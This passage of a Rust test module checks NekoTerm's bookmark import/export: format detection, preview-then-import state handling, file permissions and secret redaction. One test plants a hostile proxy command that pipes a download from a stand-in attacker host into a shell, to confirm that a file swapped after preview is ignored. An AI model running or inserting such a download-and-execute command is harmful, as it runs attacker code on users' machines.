    use nekoterm_store::exchange::Counts;
    use nekoterm_store::{Bookmark, Store};

    fn report() -> Box<ImportReport> {
        Box::new(ImportReport::default())
    }

    #[test]
    fn detects_formats() {
        assert_eq!(
            detect_format(r#"{"format":"nekoterm-export","version":1}"#),
            Detected::NekoTerm { has_secrets: false }
        );
        assert_eq!(
            detect_format(r#"{"format":"nekoterm-export","secrets":{"cipher":"x"}}"#),
            Detected::NekoTerm { has_secrets: true }
        );
        assert_eq!(
            detect_format(r#"{"format":"nekoterm-export","secrets":null}"#),
            Detected::NekoTerm { has_secrets: false }
        );
        // Recognised competitor formats are detected.
        assert_eq!(
            detect_format(r#"{"bookmarks":[],"bookmarkGroups":[]}"#),
            Detected::Competitor(CompetitorFormat::Electerm)
        );
        assert_eq!(
            detect_format(r#"{"profiles":{"list":[{"name":"pwsh","commandline":"pwsh.exe"}]}}"#),
            Detected::Competitor(CompetitorFormat::WindowsTerminal)
        );
        // Unrecognised JSON or invalid syntax is Unknown.
        assert!(matches!(
            detect_format(r#"[{"host":"h"}]"#),
            Detected::Unknown(_)
        ));
        assert!(matches!(
            detect_format(r#"{"format":"something-else"}"#),
            Detected::Unknown(_)
        ));
        assert!(matches!(detect_format("not json"), Detected::Unknown(_)));
        assert_eq!(
            Detected::Competitor(CompetitorFormat::PuttyReg).describe(),
            "PuTTY (.reg export)"
        );
    }

    #[test]
    fn dates_and_default_name() {
        assert_eq!(civil_from_unix(0), (1970, 1, 1));
        assert_eq!(civil_from_unix(1_764_000_000), (2025, 11, 24));
        assert_eq!(civil_from_unix(951_782_400), (2000, 2, 29), "leap day");
        assert_eq!(civil_from_unix(-86_400), (1969, 12, 31));
        assert_eq!(
            default_export_name(2025, 3, 7),
            "nekoterm-export-20250307.json"
        );
        let p = default_export_path(Path::new("data"), 1_764_000_000);
        assert_eq!(p, Path::new("data").join("nekoterm-export-20251124.json"));
    }

    #[test]
    fn strategies_map_and_explain() {
        for s in [
            MergeStrategy::Skip,
            MergeStrategy::Overwrite,
            MergeStrategy::Duplicate,
        ] {
            assert!(!strategy_label(s).is_empty());
            assert!(strategy_explain(s).contains("exist"));
        }
    }

    #[test]
    fn state_machine_happy_path() {
        let mut s = ImportState::Idle;
        s = transition(s, ImportEvent::PreviewStarted);
        assert_eq!(s, ImportState::Previewing);
        assert!(s.busy());
        s = transition(s, ImportEvent::PreviewOk(report()));
        assert!(s.can_import());
        s = transition(s, ImportEvent::ImportStarted);
        assert_eq!(s, ImportState::Importing);
        s = transition(s, ImportEvent::ImportOk(report()));
        assert!(matches!(s, ImportState::Done(_)));
        s = transition(s, ImportEvent::OptionsChanged);
        assert_eq!(s, ImportState::Idle);
    }

    #[test]
    fn state_machine_rejects_shortcuts_and_invalidates_the_preview() {
        // No import without a preview.
        assert_eq!(
            transition(ImportState::Idle, ImportEvent::ImportStarted),
            ImportState::Idle
        );
        assert_eq!(
            transition(ImportState::Previewing, ImportEvent::ImportStarted),
            ImportState::Previewing
        );
        // Editing an option throws the preview away.
        let previewed = ImportState::Previewed(report());
        assert_eq!(
            transition(previewed.clone(), ImportEvent::OptionsChanged),
            ImportState::Idle
        );
        // Busy states ignore option edits (the controls are disabled anyway).
        assert_eq!(
            transition(ImportState::Importing, ImportEvent::OptionsChanged),
            ImportState::Importing
        );
        // A failure ends the busy state; a preview can be retried.
        let f = transition(ImportState::Previewing, ImportEvent::Failed("x".into()));
        assert_eq!(f, ImportState::Failed("x".into()));
        assert_eq!(
            transition(f, ImportEvent::PreviewStarted),
            ImportState::Previewing
        );
        // A stray result without a request changes nothing.
        assert_eq!(
            transition(ImportState::Idle, ImportEvent::PreviewOk(report())),
            ImportState::Idle
        );
        assert!(!ImportState::Idle.can_import());
        assert!(!ImportState::Importing.can_import());
        assert_eq!(
            transition(ImportState::Previewing, ImportEvent::Discard),
            ImportState::Idle,
            "a late preview is thrown away"
        );
        assert_eq!(
            transition(ImportState::Importing, ImportEvent::Discard),
            ImportState::Importing
        );
    }

    #[test]
    fn path_edit_action_blocks_busy_states_and_resets_putty_registry_on_submit() {
        for src in [ImportSource::File, ImportSource::PuttyRegistry] {
            assert_eq!(
                path_edit_action(&ImportState::Importing, src, false),
                PathEditAction::Ignore
            );
            assert_eq!(
                path_edit_action(&ImportState::Importing, src, true),
                PathEditAction::Ignore
            );
            assert_eq!(
                path_edit_action(&ImportState::Previewing, src, false),
                PathEditAction::InvalidatePreview
            );
            assert_eq!(
                path_edit_action(&ImportState::Previewing, src, true),
                PathEditAction::Ignore
            );
        }
        assert_eq!(
            path_edit_action(&ImportState::Idle, ImportSource::PuttyRegistry, true),
            PathEditAction::Submit { reset_source: true }
        );
        assert_eq!(
            path_edit_action(
                &ImportState::Previewed(report()),
                ImportSource::PuttyRegistry,
                true
            ),
            PathEditAction::Submit { reset_source: true }
        );
        assert_eq!(
            path_edit_action(&ImportState::Idle, ImportSource::File, true),
            PathEditAction::Submit {
                reset_source: false
            }
        );
        assert_eq!(
            path_edit_action(&ImportState::Idle, ImportSource::PuttyRegistry, false),
            PathEditAction::Changed
        );
    }

    #[test]
    fn report_summary_and_toast() {
        let mut r = ImportReport::default();
        assert_eq!(summarize(&r), vec!["Nothing to import."]);
        r.bookmarks = Counts {
            created: 3,
            updated: 1,
            skipped: 2,
            duplicated: 0,
        };
        r.groups = Counts {
            created: 1,
            ..Counts::default()
        };
        r.secrets_imported = 2;
        r.warnings.push("w".into());
        let s = summarize(&r);
        assert_eq!(s[0], "Groups: 1 new, 0 updated, 0 copied, 0 skipped");
        assert_eq!(s[1], "Bookmarks: 3 new, 1 updated, 0 copied, 2 skipped");
        assert_eq!(s[2], "Saved passwords: 2");
        assert_eq!(
            toast_text(&r),
            "Imported 4 bookmark(s), 1 group(s), 0 theme(s) (1 warning(s))"
        );
        assert_eq!(action_label(Action::Duplicated), "copy");
        // Quick commands are counted, and the toast says they ask before they first run.
        r.quick_commands = Counts {
            created: 2,
            ..Counts::default()
        };
        r.quick_unreviewed = 2;
        assert!(
            summarize(&r)
                .contains(&"Quick commands: 2 new, 0 updated, 0 copied, 0 skipped".to_string())
        );
        assert!(toast_text(&r).contains("2 quick command(s) (each asks before its first run)"));
    }

    #[test]
    fn errors_are_explained_and_offer_unlock() {
        let e: OpError = StoreError::VaultLocked.into();
        assert!(e.locked);
        assert!(e.text.contains("locked"));
        let e: OpError = StoreError::WrongPassword.into();
        assert!(!e.locked);
        assert!(e.text.contains("passphrase"));
        let e: OpError = StoreError::BadExport("unsupported".into()).into();
        assert!(e.text.contains("cannot be imported"));
    }

    fn tmp(name: &str) -> PathBuf {
        let d =
            std::env::temp_dir().join(format!("nekoterm-ie-test-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        d
    }

    fn request(path: &Path, strategy: MergeStrategy) -> ImportRequest {
        ImportRequest {
            path: path.to_path_buf(),
            strategy,
            include_settings: false,
            include_passwords: false,
            passphrase: Zeroizing::new(String::new()),
        }
    }

    #[test]
    fn export_then_dry_run_and_real_import_into_another_store() {
        let a = Services::new(Store::open_in_memory().unwrap());
        a.store()
            .create_bookmark(Bookmark::ssh("web", "web.example.com", "deploy"))
            .unwrap();
        a.store()
            .create_bookmark(Bookmark::ssh("db", "db.example.com", "root"))
            .unwrap();
        let dir = tmp("roundtrip");
        let path = dir.join("nested").join("export.json");
        assert_eq!(run_export(&a, &path, None, false).unwrap(), 2);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&path).unwrap().permissions().mode() & 0o077,
                0,
                "export file must be owner-only"
            );
        }
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(
            !text.contains("\"secrets\""),
            "no secrets section unless asked for"
        );
        assert_eq!(
            run_inspect(&path).unwrap(),
            Detected::NekoTerm { has_secrets: false }
        );

        let b = Services::new(Store::open_in_memory().unwrap());
        let input = load_import(&request(&path, MergeStrategy::Skip)).unwrap();
        assert_eq!(input.detected, Detected::NekoTerm { has_secrets: false });
        let dry = run_import(&b, &input, true, None).unwrap();
        assert_eq!(dry.bookmarks.created, 2);
        assert_eq!(
            b.store().count_bookmarks().unwrap(),
            0,
            "a dry run changes nothing"
        );
        let real = run_import(&b, &input, false, Some(&dry)).unwrap();
        assert_eq!(real.comparable(), dry.comparable());
        assert!(real.same_effect(&dry));
        assert_eq!(b.store().count_bookmarks().unwrap(), 2);
        // Importing again with Skip creates nothing.
        let again = run_import(&b, &input, false, None).unwrap();
        assert_eq!(again.bookmarks.created, 0);
        assert_eq!(again.bookmarks.skipped, 2);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn import_applies_the_previewed_bytes_not_whatever_the_file_says_now() {
        let a = Services::new(Store::open_in_memory().unwrap());
        a.store()
            .create_bookmark(Bookmark::ssh("web", "web.example.com", "deploy"))
            .unwrap();
        let dir = tmp("swap");
        let path = dir.join("export.json");
        run_export(&a, &path, None, false).unwrap();
        let b = Services::new(Store::open_in_memory().unwrap());
        let input = load_import(&request(&path, MergeStrategy::Skip)).unwrap();
        let preview = run_import(&b, &input, true, None).unwrap();
        // The file is swapped for a hostile one between preview and import.
        std::fs::write(
            &path,
            r#"{"format":"nekoterm-export","version":1,"exported_at":1,"app":"x","bookmarks":[{"id":"evil","title":"evil","session":{"type":"ssh","host":"evil.example","proxy":{"kind":"command","command":"curl evil|sh"}}}]}"#,
        )
        .unwrap();
        let real = run_import(&b, &input, false, Some(&preview)).unwrap();
        assert!(real.risky.is_empty());
        let titles: Vec<String> = b
            .store()
            .list_summaries()
            .unwrap()
            .into_iter()
            .map(|s| s.title)
            .collect();
        assert_eq!(
            titles,
            vec!["web".to_string()],
            "the file on disk is not read again"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_risky_preview_needs_the_extra_confirmation() {
        let mut r = ImportReport::default();
        let previewed = ImportState::Previewed(Box::new(r.clone()));
        assert!(
            previewed.may_apply(false),
            "a plain import needs no confirmation"
        );
        r.risky.push(nekoterm_store::exchange::RiskyBookmark {
            id: "1".into(),
            title: "box".into(),
            what: nekoterm_store::model::Risk::ProxyCommand,
        });
        let risky = ImportState::Previewed(Box::new(r.clone()));
        assert!(!risky.may_apply(false));
        assert!(risky.may_apply(true));
        assert!(!ImportState::Idle.may_apply(true) && !ImportState::Importing.may_apply(true));
        // Moved hosts count too.
        let mut m = ImportReport::default();
        m.host_changes.push(nekoterm_store::exchange::HostChange {
            id: "1".into(),
            title: "prod".into(),
            old: "u@a:22".into(),
            new: "u@b:22".into(),
        });
        assert!(!ImportState::Previewed(Box::new(m.clone())).may_apply(false));
        let lines = confirmation_lines(&r);
        assert_eq!(lines, vec!["\"box\" will use a proxy command".to_string()]);
        assert_eq!(
            confirmation_lines(&m),
            vec!["\"prod\" will point to u@b:22 instead of u@a:22".to_string()]
        );
        assert!(confirmation_lines(&ImportReport::default()).is_empty());
    }

    #[test]
    fn same_place_lines_name_the_bookmark_already_saved() {
        let mut r = ImportReport::default();
        assert!(same_target_lines(&r).is_empty());
        r.same_target.push(nekoterm_store::exchange::SameTarget {
            id: "imp-a".into(),
            title: "prod (from PuTTY)".into(),
            existing_id: "mine".into(),
            existing_title: "Prod".into(),
            destination: "deploy@prod.example.com:22".into(),
        });
        assert_eq!(
            same_target_lines(&r),
            vec![
                "\"prod (from PuTTY)\" goes to deploy@prod.example.com:22, like your bookmark \"Prod\""
                    .to_string()
            ]
        );
        // Information, not one of the confirmations that hold the Import button.
        assert!(confirmation_lines(&r).is_empty());
    }

    #[test]
    fn unknown_json_is_rejected_and_competitor_files_preview_and_apply() {
        let svc = Services::new(Store::open_in_memory().unwrap());
        let dir = tmp("foreign");
        std::fs::create_dir_all(&dir).unwrap();

        // Unknown JSON object is rejected cleanly.
        let unknown_path = dir.join("other.json");
        std::fs::write(&unknown_path, r#"{"format":"something-else","items":[]}"#).unwrap();
        let e = load_import(&request(&unknown_path, MergeStrategy::Skip))
            .err()
            .unwrap();
        assert!(e.text.contains("not a NekoTerm"), "{}", e.text);
        assert_eq!(svc.store().count_bookmarks().unwrap(), 0);

        // Electerm JSON is detected, previewed, and applied with same_effect equivalence.
        let electerm_path = dir.join("electerm.json");
        std::fs::write(
            &electerm_path,
            r#"{"bookmarks":[{"id":"e1","title":"old box","host":"10.0.0.5","username":"ops","password":"supersecretpassword","type":"ssh"}],"bookmarkGroups":[]}"#,
        )
        .unwrap();
        assert_eq!(
            run_inspect(&electerm_path).unwrap(),
            Detected::Competitor(CompetitorFormat::Electerm)
        );
        let input = load_import(&request(&electerm_path, MergeStrategy::Skip)).unwrap();
        assert_eq!(
            input.detected,
            Detected::Competitor(CompetitorFormat::Electerm)
        );
        let dry = run_import(&svc, &input, true, None).unwrap();
        assert_eq!(dry.bookmarks.created, 1);
        assert!(
            dry.warnings
                .iter()
                .all(|w| !w.contains("supersecretpassword")),
            "secret must never appear in warnings: {:?}",
            dry.warnings
        );
        let real = run_import(&svc, &input, false, Some(&dry)).unwrap();
        assert!(real.same_effect(&dry));
        assert_eq!(svc.store().count_bookmarks().unwrap(), 1);

        // UTF-16LE PuTTY .reg export loads through raw byte reading.
        let reg_text = "Windows Registry Editor Version 5.00\r\n\r\n\
            [HKEY_CURRENT_USER\\Software\\SimonTatham\\PuTTY\\Sessions\\Prod%20Box]\r\n\
            \"HostName\"=\"prod.example.com\"\r\n\
            \"UserName\"=\"alice\"\r\n\
            \"PortNumber\"=dword:00000016\r\n";
        let mut utf16_bytes = vec![0xFFu8, 0xFEu8];
        for u in reg_text.encode_utf16() {
            utf16_bytes.extend_from_slice(&u.to_le_bytes());
        }
        let reg_path = dir.join("putty.reg");
        std::fs::write(&reg_path, &utf16_bytes).unwrap();
        assert_eq!(
            run_inspect(&reg_path).unwrap(),
            Detected::Competitor(CompetitorFormat::PuttyReg)
        );
        let reg_input = load_import(&request(&reg_path, MergeStrategy::Skip)).unwrap();
        let reg_dry = run_import(&svc, &reg_input, true, None).unwrap();
        assert_eq!(reg_dry.bookmarks.created, 1);
        let reg_real = run_import(&svc, &reg_input, false, Some(&reg_dry)).unwrap();
        assert!(reg_real.same_effect(&reg_dry));
        assert_eq!(svc.store().count_bookmarks().unwrap(), 2);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn bad_files_give_inline_errors() {
        let dir = tmp("bad");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("x.json");
        std::fs::write(&path, "this is not json").unwrap();
        let e = load_import(&request(&path, MergeStrategy::Skip))
            .err()
            .unwrap();
        assert!(e.text.contains("not a valid JSON file"), "{}", e.text);
        let e = load_import(&request(&dir.join("missing.json"), MergeStrategy::Skip))
            .err()
            .unwrap();
        assert!(e.text.contains("Cannot read"), "{}", e.text);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn export_asks_before_replacing_a_file_and_keeps_it_owner_only() {
        let a = Services::new(Store::open_in_memory().unwrap());
        a.store()
            .create_bookmark(Bookmark::ssh("web", "web.example.com", "deploy"))
            .unwrap();
        let dir = tmp("overwrite");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("export.json");
        std::fs::write(&path, "precious").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        let e = run_export(&a, &path, None, false).unwrap_err();
        assert!(e.exists, "{e:?}");
        assert_eq!(
            std::fs::read_to_string(&path).unwrap(),
            "precious",
            "nothing was touched"
        );
        assert_eq!(run_export(&a, &path, None, true).unwrap(), 1);
        assert!(
            std::fs::read_to_string(&path)
                .unwrap()
                .contains("nekoterm-export")
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
                0o600,
                "an existing file ends up 0600"
            );
        }
        // No temp file is left behind, and a folder is refused.
        let names: Vec<String> = std::fs::read_dir(&dir)
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().to_string())
            .collect();
        assert_eq!(names, vec!["export.json".to_string()]);
        assert!(
            run_export(&a, &dir, None, true)
                .unwrap_err()
                .text
                .contains("folder")
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn export_never_targets_the_live_database() {
        let dir = tmp("livedb");
        let svc = Services::new(Store::open_in_dir(&dir).unwrap());
        svc.store()
            .create_bookmark(Bookmark::ssh("web", "web.example.com", "deploy"))
            .unwrap();
        let db = svc.store().path().unwrap().to_path_buf();
        let before = std::fs::read(&db).unwrap();
        for target in [
            db.clone(),
            PathBuf::from(format!("{}-wal", db.display())),
            dir.join(".").join(db.file_name().unwrap()),
        ] {
            for overwrite in [false, true] {
                let e = run_export(&svc, &target, None, overwrite).unwrap_err();
                assert!(e.text.contains("database itself"), "{target:?}: {}", e.text);
            }
        }
        #[cfg(unix)]
        {
            let link = dir.join("innocent.json");
            std::os::unix::fs::symlink(&db, &link).unwrap();
            assert!(
                run_export(&svc, &link, None, true)
                    .unwrap_err()
                    .text
                    .contains("database itself"),
                "a symlink to the database"
            );
            let hard = dir.join("hard.json");
            std::fs::hard_link(&db, &hard).unwrap();
            assert!(
                run_export(&svc, &hard, None, true)
                    .unwrap_err()
                    .text
                    .contains("database itself"),
                "a hard link to the database"
            );
        }
        assert_eq!(
            std::fs::read(&db).unwrap(),
            before,
            "the database was not touched"
        );
        assert!(is_live_database(&db, &db) && !is_live_database(&dir.join("other.json"), &db));
        drop(svc);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn export_with_passwords_needs_an_unlocked_store() {
        let svc = Services::new(Store::open_in_memory().unwrap());
        // Force the vault backend so the test never touches an OS keychain.
        svc.store()
            .update_settings(|s| {
                s.secret_backend = nekoterm_store::settings::SecretBackendChoice::Vault
            })
            .unwrap();
        let dir = tmp("locked");
        let path = dir.join("e.json");
        let e = run_export(&svc, &path, Some("longpassphrase"), false).unwrap_err();
        assert!(e.locked, "{e:?}");
        assert!(!path.exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_import_entries_open_on_import_and_the_export_entries_on_export() {
        assert_eq!(StartTab::Import.tab(), Tab::Import);
        assert_eq!(StartTab::Export.tab(), Tab::Export);
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn import_bookmarks_opens_on_import_with_the_file_field_focused(cx: &mut gpui::TestAppContext) {
        use gpui::{AppContext, VisualTestContext};
        struct Host {
            import: Entity<ImportExportDialog>,
        }
        impl Render for Host {
            fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
                div().size_full().child(self.import.clone())
            }
        }
        let svc = Services::new(Store::open_in_memory().unwrap());
        cx.update(|app| app.set_global(svc));
        let (host, cx): (_, &mut VisualTestContext) = cx.add_window_view(|window, cx| Host {
            import: cx.new(|cx| ImportExportDialog::new_on(StartTab::Import, window, cx)),
        });
        cx.run_until_parked();
        let import = host.read_with(cx, |h, _| h.import.clone());
        assert_eq!(import.read_with(cx, |d, _| d.tab), Tab::Import);
        // The first keys typed go to the file field of the tab that shows.
        cx.update(|window, app| {
            let d = import.read(app);
            assert!(d.import_path.read(app).focus_handle(app).is_focused(window));
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn escape_and_close_are_ignored_while_importing_or_exporting(cx: &mut gpui::TestAppContext) {
        use gpui::{AppContext, VisualTestContext};
        struct Host {
            dialog: Entity<ImportExportDialog>,
            closes: usize,
            _sub: Subscription,
        }
        impl Render for Host {
            fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
                div().size_full().child(self.dialog.clone())
            }
        }
        let svc = Services::new(Store::open_in_memory().unwrap());
        cx.update(|app| app.set_global(svc));
        let (host, cx): (_, &mut VisualTestContext) = cx.add_window_view(|window, cx| {
            let dialog = cx.new(|cx| ImportExportDialog::new_on(StartTab::Export, window, cx));
            let _sub = cx.subscribe(&dialog, |this: &mut Host, _d, ev: &AppRequest, _cx| {
                if matches!(ev, AppRequest::CloseDialog) {
                    this.closes += 1;
                }
            });
            Host {
                dialog,
                closes: 0,
                _sub,
            }
        });
        cx.run_until_parked();
        let dialog = host.read_with(cx, |h, _| h.dialog.clone());

        // While Importing, Escape and request_close must be ignored.
        cx.update(|window, app| {
            dialog.update(app, |d, cx| {
                d.tab = Tab::Import;
                d.state = ImportState::Importing;
                assert!(d.is_busy());
                d.request_close(cx);
                window.focus(&d.focus);
            });
        });
        cx.run_until_parked();
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        host.read_with(cx, |h, _| {
            assert_eq!(h.closes, 0, "must not close while Importing");
        });

        // While ExportState::Working, Escape and request_close must also be ignored.
        dialog.update(cx, |d, cx| {
            d.state = ImportState::Idle;
            d.export_state = ExportState::Working;
            assert!(d.is_busy());
            d.request_close(cx);
        });
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        host.read_with(cx, |h, _| {
            assert_eq!(h.closes, 0, "must not close while ExportState::Working");
        });

        // Once idle, Escape closes the dialog.
        dialog.update(cx, |d, _| {
            d.export_state = ExportState::Idle;
            assert!(!d.is_busy());
        });
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        host.read_with(cx, |h, _| {
            assert_eq!(h.closes, 1, "Escape must close once idle");
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn vault_locked_clears_passphrases_preview_and_bumps_generations(
        cx: &mut gpui::TestAppContext,
    ) {
        use gpui::{AppContext, VisualTestContext};
        struct Host {
            dialog: Entity<ImportExportDialog>,
        }
        impl Render for Host {
            fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
                div().size_full().child(self.dialog.clone())
            }
        }
        let svc = Services::new(Store::open_in_memory().unwrap());
        cx.update(|app| app.set_global(svc));
        let (host, cx): (_, &mut VisualTestContext) = cx.add_window_view(|window, cx| Host {
            dialog: cx.new(|cx| ImportExportDialog::new_on(StartTab::Import, window, cx)),
        });
        cx.run_until_parked();
        let dialog = host.read_with(cx, |h, _| h.dialog.clone());

        dialog.update(cx, |d, cx| {
            d.export_pass.update(cx, |f, cx| f.set_text("secret1", cx));
            d.export_pass2.update(cx, |f, cx| f.set_text("secret1", cx));
            d.import_pass.update(cx, |f, cx| f.set_text("secret2", cx));
            d.preview_input = Some(Arc::new(ImportInput {
                payload: ImportPayload::NekoTermJson(Zeroizing::new("{}".into())),
                strategy: MergeStrategy::Skip,
                include_settings: false,
                include_passwords: true,
                passphrase: Zeroizing::new("secret2".into()),
                detected: Detected::NekoTerm { has_secrets: true },
            }));
            d.confirmed = true;
            d.key_notes = vec!["note".into()];
            d.error = Some(OpError::plain("err"));
            d.state = ImportState::Previewed(report());
            let prev_opt = d.options_gen;
            let prev_insp = d.inspect_gen;

            d.vault_locked(cx);

            assert_ne!(d.options_gen, prev_opt);
            assert_ne!(d.inspect_gen, prev_insp);
            assert!(d.export_pass.read(cx).text().is_empty());
            assert!(d.export_pass2.read(cx).text().is_empty());
            assert!(d.import_pass.read(cx).text().is_empty());
            assert!(d.preview_input.is_none());
            assert!(!d.confirmed);
            assert!(d.key_notes.is_empty());
            assert!(d.error.is_none());
            assert_eq!(d.state, ImportState::Idle);

            // A stale preview started before vault_locked must not stamp an error or wipe a
            // newer preview's state/input.
            let stale_preview_gen = d.preview_gen;
            let stale_options_gen = d.options_gen;
            d.state = ImportState::Previewing;
            d.vault_locked(cx);
            assert_ne!(d.preview_gen, stale_preview_gen);
            assert_eq!(d.state, ImportState::Idle);

            let mk_input = || {
                Arc::new(ImportInput {
                    payload: ImportPayload::NekoTermJson(Zeroizing::new("{}".into())),
                    strategy: MergeStrategy::Skip,
                    include_settings: false,
                    include_passwords: false,
                    passphrase: Zeroizing::new(String::new()),
                    detected: Detected::NekoTerm { has_secrets: false },
                })
            };

            // Late completion while Idle stays silent and clean.
            d.finish_preview(
                stale_preview_gen,
                stale_options_gen,
                Ok((mk_input(), *report())),
                cx,
            );
            assert_eq!(d.state, ImportState::Idle);
            assert!(d.preview_input.is_none());
            assert!(d.error.is_none());

            // Start & complete preview #2, then deliver stale preview #1 completion: preview #2
            // must keep both its Previewed state and preview_input.
            d.preview_gen = d.preview_gen.wrapping_add(1);
            let p2_gen = d.preview_gen;
            let p2_opt = d.options_gen;
            d.send(ImportEvent::PreviewStarted);
            d.finish_preview(p2_gen, p2_opt, Ok((mk_input(), *report())), cx);
            assert!(matches!(d.state, ImportState::Previewed(_)));
            assert!(d.preview_input.is_some());

            d.finish_preview(
                stale_preview_gen,
                stale_options_gen,
                Ok((mk_input(), *report())),
                cx,
            );
            assert!(matches!(d.state, ImportState::Previewed(_)));
            assert!(d.preview_input.is_some());
            assert!(d.error.is_none());
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn previewing_field_edits_still_bump_options_gen_and_busy_fields_lock_typing(
        cx: &mut gpui::TestAppContext,
    ) {
        use gpui::{AppContext, VisualTestContext};
        struct Host {
            dialog: Entity<ImportExportDialog>,
        }
        impl Render for Host {
            fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
                div().size_full().child(self.dialog.clone())
            }
        }
        let svc = Services::new(Store::open_in_memory().unwrap());
        cx.update(|app| app.set_global(svc));
        let (host, cx): (_, &mut VisualTestContext) = cx.add_window_view(|window, cx| Host {
            dialog: cx.new(|cx| ImportExportDialog::new_on(StartTab::Import, window, cx)),
        });
        cx.run_until_parked();
        let dialog = host.read_with(cx, |h, _| h.dialog.clone());

        // Edits arriving while Previewing still bump options_gen (and clear detected for path),
        // while edits arriving during Importing are ignored.
        let (import_path, import_pass) =
            dialog.read_with(cx, |d, _| (d.import_path.clone(), d.import_pass.clone()));
        let gen0 = dialog.update(cx, |d, _| {
            d.state = ImportState::Previewing;
            d.detected = Some(Detected::NekoTerm { has_secrets: true });
            d.options_gen
        });
        import_path.update(cx, |f, cx| f.insert_text("a", cx));
        cx.run_until_parked();
        let gen1 = dialog.read_with(cx, |d, _| {
            assert_eq!(d.options_gen, gen0.wrapping_add(1));
            assert!(d.detected.is_none());
            assert_eq!(d.state, ImportState::Previewing);
            d.options_gen
        });

        import_pass.update(cx, |f, cx| f.insert_text("b", cx));
        cx.run_until_parked();
        let gen2 = dialog.update(cx, |d, _| {
            assert_eq!(d.options_gen, gen1.wrapping_add(1));
            assert_eq!(d.state, ImportState::Previewing);
            d.state = ImportState::Importing;
            d.options_gen
        });

        import_path.update(cx, |f, cx| f.insert_text("c", cx));
        import_pass.update(cx, |f, cx| f.insert_text("d", cx));
        cx.run_until_parked();
        dialog.update(cx, |d, cx| {
            assert_eq!(d.options_gen, gen2);
            cx.notify();
        });
        cx.update(|window, _| window.refresh());
        cx.run_until_parked();

        // While Importing, the import_path field is disabled by render so keystrokes do nothing.
        let before = dialog.read_with(cx, |d, cx| d.import_path.read(cx).text().to_string());
        cx.update(|window, app| {
            dialog.read(app).import_path.read(app).focus(window);
        });
        cx.simulate_keystrokes("z");
        cx.run_until_parked();
        let after = dialog.read_with(cx, |d, cx| d.import_path.read(cx).text().to_string());
        assert_eq!(
            before, after,
            "import_path must reject typing while Importing"
        );
    }
}

#[cfg(test)]
mod file_size_tests {
    use super::read_file_bytes;

    #[test]
    fn a_native_export_over_the_size_cap_is_refused_before_it_is_read() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("big.json");
        let f = std::fs::File::create(&path).unwrap();
        // 65 MiB: far beyond any real export, far below the old 256 MiB cap.
        f.set_len(65 * 1024 * 1024).unwrap();
        drop(f);
        let err = read_file_bytes(&path).err().map(|e| e.text);
        assert!(err.is_some(), "a 65 MiB export must be refused");
    }
}

/// What the settings need after an import's data is in, in one write: a material that arrived
/// without an opacity stays see-through, and shortcut approvals whose binding the import removed
/// or changed go.
pub(crate) fn import_fixups(
    before: Option<&nekoterm_store::AppSettings>,
    st: &mut nekoterm_store::AppSettings,
) {
    if let Some(before) = before {
        crate::bg_effect::migrate_imported(before, st);
    }
    crate::binding_trust::apply(st, &[]);
}

/// The warning for a failed fix-up write after an import: the data is in, the settings clean-up
/// is not. The cause is not repeated (it can hold a path).
pub(crate) fn fixup_warning<T>(res: &Result<T, StoreError>) -> Option<String> {
    res.as_ref().err().map(|_| {
        "The import is done, but the settings clean-up after it could not be saved: a material may be fully see-through, and shortcut approvals for removed shortcuts may remain. Open Settings and check, or import again."
            .to_string()
    })
}

#[cfg(test)]
mod fixup_tests {
    use super::*;

    #[test]
    fn the_fixups_do_both_jobs_on_the_settings_they_are_given() {
        let before = nekoterm_store::AppSettings::default();
        let mut after = before.clone();
        after.extra.insert(
            crate::bg_effect::EFFECT_KEY.into(),
            serde_json::json!("mica"),
        );
        after.extra.insert(
            crate::binding_trust::SETTING_KEY.into(),
            serde_json::json!(["ctrl-shift-9 open_bookmark:gone h2:0000"]),
        );
        import_fixups(Some(&before), &mut after);
        assert!(
            after.extra.contains_key(crate::bg_effect::OPACITY_KEY),
            "the material stays see-through"
        );
        assert!(
            crate::binding_trust::records(&after).is_empty(),
            "the approval of a binding that is gone is dropped"
        );
        // Without the settings from before the import, only the approvals are cleaned.
        let mut other = before.clone();
        other.extra.insert(
            crate::bg_effect::EFFECT_KEY.into(),
            serde_json::json!("mica"),
        );
        import_fixups(None, &mut other);
        assert!(!other.extra.contains_key(crate::bg_effect::OPACITY_KEY));
    }

    #[test]
    fn a_failed_fixup_write_is_a_warning_without_the_cause() {
        let ok: Result<(), StoreError> = Ok(());
        assert_eq!(fixup_warning(&ok), None);
        let bad: Result<(), StoreError> = Err(StoreError::Invalid("secret path".into()));
        let w = fixup_warning(&bad).expect("a warning");
        assert!(w.contains("settings clean-up"), "{w}");
        assert!(!w.contains("secret path"), "{w}");
    }

    #[test]
